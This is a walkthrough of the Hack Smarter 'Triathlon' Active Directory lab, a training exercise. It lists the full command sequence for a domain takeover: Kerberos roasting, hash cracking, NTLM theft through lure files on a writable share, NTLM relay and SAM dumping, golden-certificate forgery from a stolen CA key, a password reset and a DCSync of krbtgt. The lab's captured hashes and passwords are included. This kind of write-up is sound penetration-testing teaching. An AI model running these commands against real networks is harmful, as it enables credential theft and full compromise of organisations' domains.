# Hack Smarter — Triathlon (Hard / AD) Walkthrough

> **Lab:** Triathlon (Hard)  
> **Platform:** Hack Smarter Labs  
> **Author:** Brady McLaughlin  
> **Objective:** Full Active Directory compromise — retrieve the NTLM hash of the `krbtgt` account.  
> **Date:** 2026-12-22

---

## Table of Contents

1. [Scenario & Scope](#scenario--scope)
2. [Network Reconnaissance](#network-reconnaissance)
3. [Hostname & Domain Discovery](#hostname--domain-discovery)
4. [Username Enumeration (OSINT + Kerbrute)](#username-enumeration-osint--kerbrute)
5. [AS-REP Roasting](#as-rep-roasting)
6. [Blind Kerberoasting via No-Preauth](#blind-kerberoasting-via-no-preauth)
7. [Cracking the TGS Hash](#cracking-the-tgs-hash)
8. [Domain Enumeration as `j.reed`](#domain-enumeration-as-jreed)
9. [BloodHound Analysis](#bloodhound-analysis)
10. [NTLM Theft via Writable Share](#ntlm-theft-via-writable-share)
11. [NTLM Relay to BIKE-SRV](#ntlm-relay-to-bike-srv)
12. [LSA Secrets & Cracking `m.pearson`](#lsa-secrets--cracking-mpearson)
13. [Stolen CA Attack (Golden Certificate)](#stolen-ca-attack-golden-certificate)
14. [PKINIT Failure & Schannel Fallback](#pkinit-failure--schannel-fallback)
15. [DCSync `krbtgt`](#dcsync-krbtgt)
16. [Attack Chain Summary](#attack-chain-summary)

---

## Scenario & Scope

An elite U.S. triathlon team requested a penetration test of its internal Active Directory environment. We were provided with VPN access only, without any credentials, usernames, or documentation.

**Objective:** Demonstrate full domain compromise by retrieving the NTLM hash of the `krbtgt` account.

**In-scope assets:**

| Host | IP | Role |
|---|---|---|
| `RUN-SRV.tri.lab` | `10.1.201.75` | Domain Controller |
| `BIKE-SRV.tri.lab` | `10.1.83.227` | Member Server (IIS 10 on port 80) |
| `SWIM-SRV.tri.lab` | `10.1.138.115` | Member Server (Enterprise CA: `tri-CA`) |

**Attacker VPN interface:** `tun0` — `10.200.148.223/16`

---

## Network Reconnaissance

### Full Port Scan with RustScan + Nmap

```bash
rustscan -a 10.1.83.227,10.1.201.75,10.1.138.115 -- -Pn -sV -sC
```

**Why this command:**
- `-a` — Specifies all three target hosts in a single invocation.
- `-- -Pn -sV -sC` — Passes the remaining arguments to Nmap.
  - `-Pn` — Disables host discovery. Windows hosts frequently block ICMP echo requests, so this option prevents Nmap from incorrectly identifying them as down.
  - `-sV` — Performs service and version detection.
  - `-sC` — Runs the default NSE script set to gather additional service information.

![alt text](image.png)

### Key Findings

| Host | Hostname | Open Ports | Notes |
|---|---|---|---|
| `10.1.201.75` | `RUN-SRV.tri.lab` | 53, 88, 135, 139, 389, 445, 464, 593, 636, 3268, 3269, 3389, 5985, 9389 | **Domain Controller** — Kerberos (88), LDAP/LDAPS (389/636), Global Catalog (3268/3269), DNS (53), WinRM (5985). SMB signing is required. |
| `10.1.83.227` | `BIKE-SRV.tri.lab` | 80, 135, 139, 445, 3389 | IIS 10.0 on port 80. SMB signing is enabled but not required. |
| `10.1.138.115` | `SWIM-SRV.tri.lab` | 135, 445, 3389 | SMB signing is enabled but not required. Hosts the Enterprise CA (`tri-CA`). |

**Critical observations:**
- **Domain:** `tri.lab` (NetBIOS: `TRI`).
- **CA:** `tri-CA`, installed on `SWIM-SRV` (identified from the SSL certificate Issuer field: `commonName=tri-CA/domainComponent=tri`).
- **SMB signing:** Both `BIKE-SRV` and `SWIM-SRV` allow connections without mandatory SMB signing. This configuration enables the NTLM relay attack used later in the walkthrough.

---

## Hostname & Domain Discovery

Before interacting with Kerberos, ensure that the target hostnames can be resolved. Add the discovered hostnames to `/etc/hosts`:

```bash
sudo tee -a /etc/hosts <<'EOF'
10.1.201.75   RUN-SRV.tri.lab RUN-SRV tri.lab TRI
10.1.83.227   BIKE-SRV.tri.lab BIKE-SRV
10.1.138.115  SWIM-SRV.tri.lab SWIM-SRV
EOF
```

**Why:** Kerberos relies on Service Principal Names (SPNs), which are associated with hostnames rather than IP addresses. Proper hostname resolution is also important for LDAP and SMB operations that use Kerberos authentication.

Verify that anonymous LDAP queries are permitted:

```bash
ldapsearch -x -H ldap://RUN-SRV.tri.lab -s base -b "" namingContexts defaultNamingContext
```

**Output:** `defaultNamingContext: DC=tri,DC=lab` — confirms the Active Directory domain name and verifies that the Domain Controller is reachable.

---

## Username Enumeration (OSINT + Kerbrute)

The lab scenario mentions an elite U.S. triathlon team. This provides an OSINT lead for identifying potential usernames.

Search for the **USA Triathlon Elite National Team** and collect publicly available athlete names:

https://www.usatriathlon.org/articles/news/usa-triathlon-announces-2025-u-s-elite-triathlon-national-team

![alt text](image-1.png)

We compiled a list of athletes from the 2024/2025 U.S. Elite Triathlon National Team and generated common Active Directory username permutations.

### Building the Username Dictionary

```bash
cat > names.txt <<'EOF'
Taylor Knibb
Morgan Pearson
Seth Rider
Katie Zaferes
Matt McElroy
Kirsten Kasper
Summer Rappaport
Kevin McDowell
Tamara Gorman
Ben Kanute
Taylor Spivey
John Reed
EOF

# Generate f.last format
awk '{print tolower(substr($1,1,1))"."tolower($2)}' names.txt | sort -u > users_flast.txt
```

**Why `f.last`:** Many enterprise Active Directory environments use the `first-initial.lastname` naming convention. Other formats, such as `first.last`, `flast`, and `first_last`, were tested first but returned no valid usernames.

### Installing Kerbrute

```bash
wget https://github.com/ropnop/kerbrute/releases/download/v1.0.3/kerbrute_linux_amd64
chmod +x kerbrute_linux_amd64
sudo mv kerbrute_linux_amd64 /usr/local/bin/kerbrute
```

### Running User Enumeration

```bash
kerbrute userenum -d tri.lab --dc 10.1.201.75 users_flast.txt -o valid_users.txt
```

**How it works:** Kerbrute sends Kerberos AS-REQ requests to identify valid usernames. If a username exists, the KDC typically responds with `KDC_ERR_PREAUTH_REQUIRED`. If the username does not exist, the KDC responds with `KDC_ERR_C_PRINCIPAL_UNKNOWN`.

This enumeration technique does not require submitting an incorrect password and therefore does not increment failed-logon counters or trigger account lockouts.

**Results — 3 valid usernames:**

```text
j.reed@tri.lab
m.pearson@tri.lab
t.spivey@tri.lab
```

---

## AS-REP Roasting

With valid usernames identified, the next step is to check for accounts configured with the `UF_DONT_REQUIRE_PREAUTH` flag.

These accounts do not require Kerberos pre-authentication, allowing an attacker to request an AS-REP response without knowing the account's password.

```bash
echo "t.spivey" > target_user.txt
impacket-GetNPUsers tri.lab/ -dc-ip 10.1.201.75 -usersfile target_user.txt -format hashcat -outputfile asrep_spivey.txt
```

**Why this command:**
- `tri.lab/` — Uses an empty credential context to perform an unauthenticated request.
- `-usersfile` — Specifies the username to test.
- `-format hashcat` — Outputs the hash in Hashcat-compatible format.
- `-outputfile` — Saves the retrieved hash to a file.

**Result:** `t.spivey` returned an AS-REP hash:

```text
$krb5asrep$23$t.spivey@TRI.LAB:a59d6f26c9cb57e038c3c91d282cb52d$...
```

### Cracking Attempt

```bash
hashcat -m 18200 asrep_spivey.txt /usr/share/wordlists/rockyou.txt
```

**Result:** Exhausted — 0 recovered. According to the lab's design, this AS-REP hash is not intended to be cracked.

**Why:** The important finding is that `t.spivey` has Kerberos pre-authentication disabled. This account can be used in the subsequent no-preauthentication Kerberos workflow to request service tickets for other accounts without knowing its password. This leads to the next technique: **Blind Kerberoasting**.

---

## Blind Kerberoasting via No-Preauth

**Key insight:** Traditional Kerberoasting requires an authenticated Kerberos session with a valid TGT to request TGS tickets for accounts with registered SPNs.

However, an account configured with `UF_DONT_REQUIRE_PREAUTH` can provide an alternative authentication path. In this lab, the no-preauthentication account is used to request a TGS ticket for another service account without knowing its password.

```bash
echo "j.reed" > spn_target.txt
impacket-GetUserSPNs tri.lab/ -dc-host 10.1.201.75 -no-preauth t.spivey -usersfile spn_target.txt -request -outputfile kerb.txt
```

**Why each flag:**
- `-no-preauth t.spivey` — Specifies the account that does not require Kerberos pre-authentication.
- `-usersfile spn_target.txt` — Specifies the target service account. In this case, `j.reed` is the account being targeted for Kerberoasting.
- `-request` — Requests the TGS ticket.
- `-dc-host 10.1.201.75` — Specifies the Domain Controller.

**Common error encountered:**

```text
[-] Principal: m.pearson - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN
```

This occurred because `m.pearson` does not have an SPN registered and therefore cannot be targeted through this Kerberoasting workflow.

**Successful result — TGS hash for `j.reed`:**

```text
$krb5tgs$23$*j.reed$TRI.LAB$j.reed*$5e35690e...:...
```

---

## Cracking the TGS Hash

With the TGS hash obtained, the next step is to perform offline password cracking using Hashcat.

```bash
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best66.rule -O
```

**Why this command:**
- `-m 13100` — Specifies Kerberos 5, etype 23, TGS-REP.
- `-r best66.rule` — Applies password mutation rules because the original `rockyou.txt` wordlist did not recover the password. These rules apply common transformations, such as appending numbers, changing capitalization, and substituting characters.
- `-O` — Enables optimized kernels for improved cracking performance.

**Result — cracked password:**

```text
$krb5tgs$23$*j.reed$TRI.LAB$j.reed*$...:Utah123
```

**Credentials obtained:** `tri.lab\j.reed : Utah123`

![alt text](image-2.png)

---

## Domain Enumeration as `j.reed`

With valid credentials obtained, verify authentication and enumerate the domain:

```bash
nxc smb 10.1.201.75 -u j.reed -p 'Utah123'
nxc ldap 10.1.201.75 -u j.reed -p 'Utah123' --users
nxc ldap 10.1.201.75 -u j.reed -p 'Utah123' --groups
```

### Enumerate Shares on All Hosts

```bash
nxc smb 10.1.138.115 -u j.reed -p 'Utah123' --shares
```

**Critical finding on `SWIM-SRV`:**

```text
Share           Permissions     Remark
-----           -----------     ------
ADMIN$                          Remote Admin
C$                              Default share
IPC$            READ            Remote IPC
TransitionZone$ READ,WRITE
```

`j.reed` has **READ and WRITE** permissions on `TransitionZone$`. This writable share provides the foothold for the next phase of the attack chain.

### ACL Enumeration with bloodyAD

```bash
bloodyAD --host 10.1.201.75 -d tri.lab -u j.reed -p 'Utah123' get writable --detail
```

**Result:** No direct ACL relationship was identified between `j.reed` and `j.reed_adm` or the CA object.

This indicates that the escalation path does not rely on a direct ACL relationship. Instead, it involves the writable share, NTLM relay, credential extraction, and ADCS.

---

## BloodHound Analysis

Collect Active Directory data using BloodHound Python:

```bash
bloodhound-python -u j.reed -p 'Utah123' -d tri.lab -ns 10.1.201.75 -c All
```

Import the generated JSON files into BloodHound CE and mark `j.reed` as **Owned**.

![alt text](image-3.png)

**Finding:** The built-in **Shortest Path from Owned to Domain Admins** query does not return a direct path. This is because the escalation involves certificate-based attacks through ADCS rather than a straightforward ACL relationship.

However, BloodHound confirms:

- `j.reed_adm` is a member of **Domain Admins**.
- `j.reed` has an associated administrative account named `j.reed_adm`.

**Note:** In this phase, BloodHound is primarily used to identify `j.reed_adm` as the target Domain Admin account rather than to discover a directly exploitable privilege-escalation path.

---

## NTLM Theft via Writable Share

The `TransitionZone$` share is empty but writable. According to the lab design, a simulated user (`e.ackerlund`) periodically browses this share.

The objective is to place files in the share that cause Windows to attempt authentication to an external SMB listener, allowing us to capture the NTLMv2 challenge-response.

### Method 1: Malicious `.scf` / `.lnk` Files (ntlm_theft)

```bash
cd /tmp
git clone https://github.com/Greenwolf/ntlm_theft.git
cd ntlm_theft
pip3 install xlsxwriter --break-system-packages
python3 ntlm_theft.py -g all -s 10.200.148.223 -f hacksmarter
```

**Why:** Files such as `.scf` (Shell Command File) and `.lnk` (Windows shortcut) can cause Windows Explorer to resolve remote UNC paths, such as `\\10.200.148.223\...`, when a user browses the directory.

This can trigger automatic SMB authentication to the attacker's listener without requiring the user to manually open the malicious file.

Upload the generated files:

```bash
smbclient //10.1.138.115/TransitionZone\$ -U 'tri.lab\j.reed%Utah123' -c 'lcd /tmp/ntlm_theft/hacksmarter; mput *'
```

Start Responder to capture the authentication attempt:

```bash
sudo responder -I tun0 -v
```

![alt text](image-4.png)

**Result — captured `e.ackerlund` NTLMv2 hash:**

```text
[SMB] NTLMv2-SSP Client   : 10.1.138.115
[SMB] NTLMv2-SSP Username : TRI\e.ackerlund
[SMB] NTLMv2-SSP Hash     : e.ackerlund::TRI:dde6a8c2464414a6:B584EE...
```

**Note:** The captured NTLMv2 challenge-response was not recovered using the `rockyou.txt` wordlist. The next step is to use NTLM relay rather than attempting further password cracking.

### Method 2: `nxc slinky` (Simpler)

```bash
nxc smb 10.1.138.115 -u j.reed -p 'Utah123' --shares -M slinky -o NAME=CLICKKKK_pls SERVER=10.200.148.223
```

**Why:** NetExec's `slinky` module automates the creation and upload of a malicious `.lnk` file to a writable share. This provides a faster and simpler alternative to manually generating files with `ntlm_theft`.

---

## NTLM Relay to BIKE-SRV

Since SMB signing is not required on `BIKE-SRV`, it is a potential target for relaying the captured NTLM authentication.

### Step 1: Prepare the Target List

```bash
echo "smb://10.1.83.227" > /tmp/relay_targets.txt
```

**Important:** Do not include `SWIM-SRV` (`10.1.138.115`) as a relay target. Relaying authentication back to the same host that initiated it is a reflection scenario and will not provide the intended result.

### Step 2: Stop Conflicting Listeners

```bash
sudo pkill -f responder
sudo pkill -f smbserver
sudo ss -tlnp | grep :445
```

### Step 3: Start ntlmrelayx

```bash
sudo impacket-ntlmrelayx -tf /tmp/relay_targets.txt -smb2support -l /tmp/relayed
```

**Why each flag:**
- `-tf` — Reads the relay targets from a file.
- `-smb2support` — Enables SMB2 support because `BIKE-SRV` has SMBv1 disabled.
- `-l /tmp/relayed` — Saves the collected data, including SAM and LSA information, to the specified directory.

### Step 4: Trigger the Victim

```bash
nxc smb 10.1.138.115 -u j.reed -p 'Utah123' --shares -M slinky -o NAME=once SERVER=10.200.148.223
```

### Step 5: Capture the SAM Dump

The relay succeeded:

```text
[*] Authenticating connection from TRI/E.ACKERLUND@10.1.138.115 against smb://10.1.83.227 SUCCEED [1]
[*] Target system bootKey: 0x841dce84254e425358d2d10fe21645b2
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:9a6434f863c1835d5f1baf39a544ad57:::
```

**Local Administrator NTLM hash on BIKE-SRV:**

```text
9a6434f863c1835d5f1baf39a544ad57
```

**Verification:**

```bash
nxc smb 10.1.83.227 -u Administrator -H '9a6434f863c1835d5f1baf39a544ad57' --local-auth
```

Output: `[+] BIKE-SRV\Administrator:... (Pwn3d!)`

---

## LSA Secrets & Cracking `m.pearson`

With local Administrator access to `BIKE-SRV`, the next step is to extract LSA secrets and cached domain credentials.

```bash
impacket-secretsdump -hashes ':9a6434f863c1835d5f1baf39a544ad57' Administrator@10.1.83.227
```

![alt text](image-5.png)

**Why:** Running `secretsdump` with the local Administrator hash allows us to extract:
- Local SAM account hashes.
- **Cached domain credentials** (DCC2 / MS Cache 2) belonging to domain users who have previously authenticated to the host.

**Critical output — cached domain credential for `m.pearson`:**

```text
TRI.LAB/m.pearson:$DCC2$10240#m.pearson#05b458fcb2ebb0869a4979097a6bedaa: (2025-10-06 05:25:20+00:00)
```

### Crack the DCC2 Hash

```bash
echo '$DCC2$10240#m.pearson#05b458fcb2ebb0869a4979097a6bedaa' > m.pearson.hash
hashcat -m 2100 m.pearson.hash /usr/share/wordlists/rockyou.txt
```

**Why `-m 2100`:** Hashcat mode 2100 is used for Domain Cached Credentials 2 (DCC2). This format uses PBKDF2 with 10,240 iterations, making it significantly slower to crack than standard NTLM hashes.

**Result — cracked password:**

```text
$DCC2$10240#m.pearson#05b458fcb2ebb0869a4979097a6bedaa:2silver
```

![alt text](image-6.png)

**Credentials obtained:** `tri.lab\m.pearson : 2silver`

### Verify `m.pearson` on SWIM-SRV

```bash
nxc smb 10.1.138.115 -u m.pearson -p '2silver'
```

**Result:** `(Pwn3d!)` — `m.pearson` has local Administrator privileges on `SWIM-SRV`, the Enterprise CA server.

---

## Stolen CA Attack (Golden Certificate)

Now that we have administrative access to the CA server (`SWIM-SRV`), we can back up the CA certificate and private key. This allows us to forge certificates that impersonate other domain principals.

### Step 1: Backup the CA Certificate

```bash
certipy-ad ca -backup -ca "tri-CA" -username "m.pearson@tri.lab" -password '2silver' -dc-ip 10.1.201.75 -target 10.1.138.115
```

**Why each flag:**
- `-backup` — Backs up the CA certificate and private key.
- `-ca "tri-CA"` — Specifies the CA name discovered during reconnaissance.
- `-target 10.1.138.115` — Specifies the CA server (`SWIM-SRV`). Without this option, Certipy may attempt to connect to the Domain Controller instead.
- `-dc-ip 10.1.201.75` — Specifies the Domain Controller for LDAP operations.

**Output files:**
- `tri-CA.pfx` — The CA certificate and private key.
- `pfx.p12` — The original PFX backup.

### Step 2: Forge a Certificate for `j.reed_adm`

```bash
certipy-ad forge -ca-pfx tri-CA.pfx -upn "j.reed_adm@tri.lab" -subject "CN=J.REED_ADM,CN=Users,DC=TRI,DC=LAB" -crl ldap:///
```

**Why each flag:**
- `-ca-pfx tri-CA.pfx` — Uses the backed-up CA certificate and private key to sign the forged certificate.
- `-upn "j.reed_adm@tri.lab"` — Specifies the UPN of the Domain Admin account we want to impersonate.
- `-subject "CN=J.REED_ADM,CN=Users,DC=TRI,DC=LAB"` — Specifies the target user's distinguished name.
- `-crl ldap:///` — Adds an LDAP-based CRL distribution point to the forged certificate. This was included to address the certificate revocation validation issue encountered in the lab.

**Output:** `j.reed_adm_forged.pfx`

---

## PKINIT Failure & Schannel Fallback

### Initial Attempt (PKINIT)

Attempt to authenticate using the forged certificate through Kerberos PKINIT:

```bash
certipy-ad auth -pfx j.reed_adm_forged.pfx -dc-ip 10.1.201.75 -username j.reed_adm -domain tri.lab
```

**Error encountered:**

```text
[-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERR_PADATA_TYPE_NOSUPP(KDC has no support for padata type)
```

**Why:** `KDC_ERR_PADATA_TYPE_NOSUPP` indicates that the KDC does not support the requested pre-authentication data type. In this scenario, the error suggests that the Domain Controller is not configured to support PKINIT, potentially because it lacks the required KDC certificate.

This does not, by itself, prove that the forged certificate is invalid. The issue may be related to the Domain Controller's PKINIT configuration.

### Solution: Schannel (LDAPS) Authentication

When PKINIT is unavailable, certificate-based authentication through Schannel over LDAPS can provide an alternative authentication path.

```bash
certipy-ad auth -pfx j.reed_adm_forged.pfx -dc-ip 10.1.201.75 -ldap-shell
```

**Why `-ldap-shell`:** Instead of requesting a TGT through Kerberos PKINIT, Certipy attempts certificate-based authentication over LDAPS using Schannel.

This allows authentication through LDAP without relying on the KDC's PKINIT support.

**Result:**

```text
[*] Connecting to 'ldaps://10.1.201.75:636'
[*] Authenticated to '10.1.201.75' as: 'u:TRI\\j.reed_adm'
Type help for list of commands
#
```

We now have an interactive LDAP shell authenticated as `TRI\j.reed_adm` (Domain Admin).

### Reset the Password via LDAP Shell

**Initial mistake:** The `set_password` command was invalid in Certipy v5.1.0.

**Correct command:**

```text
change_password j.reed_adm 'NewP@ssw0rd123!'
```

![alt text](image-7.png)

**Output:**

```text
Got User DN: CN=John Admin,CN=Users,DC=tri,DC=lab
Attempting to set new password of: NewP@ssw0rd123!
Password changed successfully!
```

Exit the shell:

```text
exit
```

### Verify the New Credentials

```bash
nxc smb 10.1.201.75 -u j.reed_adm -p 'NewP@ssw0rd123!'
```

![alt text](image-8.png)

**Result:**

```text
SMB  10.1.201.75  445  RUN-SRV  [+] tri.lab\j.reed_adm:NewP@ssw0rd123! (Pwn3d!)
```

`j.reed_adm` is confirmed as a Domain Admin with administrative access to the Domain Controller.

---

## DCSync `krbtgt`

With Domain Admin credentials, the final step is to perform a DCSync operation to retrieve the NTLM hash of the `krbtgt` account.

```bash
impacket-secretsdump tri.lab/j.reed_adm:'NewP@ssw0rd123!'@10.1.201.75 -just-dc-user krbtgt
```

**Why each flag:**
- `tri.lab/j.reed_adm:'NewP@ssw0rd123!'@10.1.201.75` — Authenticates to the Domain Controller using the compromised Domain Admin account.
- `-just-dc-user krbtgt` — Limits the DCSync operation to the specified account instead of retrieving all domain account hashes.

**Result:**

![alt text](image-10.png)

**Final objective achieved:** The NTLM hash of the `krbtgt` account was successfully retrieved.

---

## Attack Chain Summary

| Step | Action | Tool | Result |
|---|---|---|---|
| 1 | Port scan & service discovery | RustScan + Nmap | Identified the DC, CA, and SMB signing configuration |
| 2 | Hostname/domain discovery | LDAP rootDSE, SSL certificates | Identified `tri.lab`, `RUN-SRV`, `BIKE-SRV`, `SWIM-SRV`, and `tri-CA` |
| 3 | Username enumeration | OSINT + Kerbrute | 3 valid users: `j.reed`, `m.pearson`, `t.spivey` |
| 4 | AS-REP Roasting | `impacket-GetNPUsers` | Retrieved the AS-REP hash for `t.spivey` |
| 5 | Blind Kerberoasting | `impacket-GetUserSPNs -no-preauth` | Retrieved the TGS hash for `j.reed` |
| 6 | Crack TGS hash | Hashcat mode 13100 + best66 rule | `j.reed : Utah123` |
| 7 | Enumerate shares | `nxc smb --shares` | Identified writable `TransitionZone$` share on SWIM-SRV |
| 8 | NTLM theft | `ntlm_theft` / `nxc slinky` + Responder | Captured `e.ackerlund` NTLMv2 challenge-response |
| 9 | NTLM relay | `impacket-ntlmrelayx -smb2support` → BIKE-SRV | Retrieved local Administrator NTLM hash `9a6434f8...` |
| 10 | LSA secrets dump | `impacket-secretsdump` | Retrieved `m.pearson` DCC2 hash |
| 11 | Crack DCC2 | Hashcat mode 2100 + rockyou | `m.pearson : 2silver` |
| 12 | Stolen CA — backup | `certipy-ad ca -backup -target SWIM-SRV` | Obtained `tri-CA.pfx` |
| 13 | Forge certificate | `certipy-ad forge -crl ldap:///` | Generated `j.reed_adm_forged.pfx` |
| 14 | PKINIT failure → Schannel | `certipy-ad auth -ldap-shell` | Obtained an interactive LDAP shell as `j.reed_adm` |
| 15 | Password reset | `change_password j.reed_adm` | Successfully reset the Domain Admin password |
| 16 | DCSync `krbtgt` | `impacket-secretsdump -just-dc-user krbtgt` | **Retrieved the `krbtgt` NTLM hash: `3e51ec78e8a47ef55791dad0f752aa69`** |

---

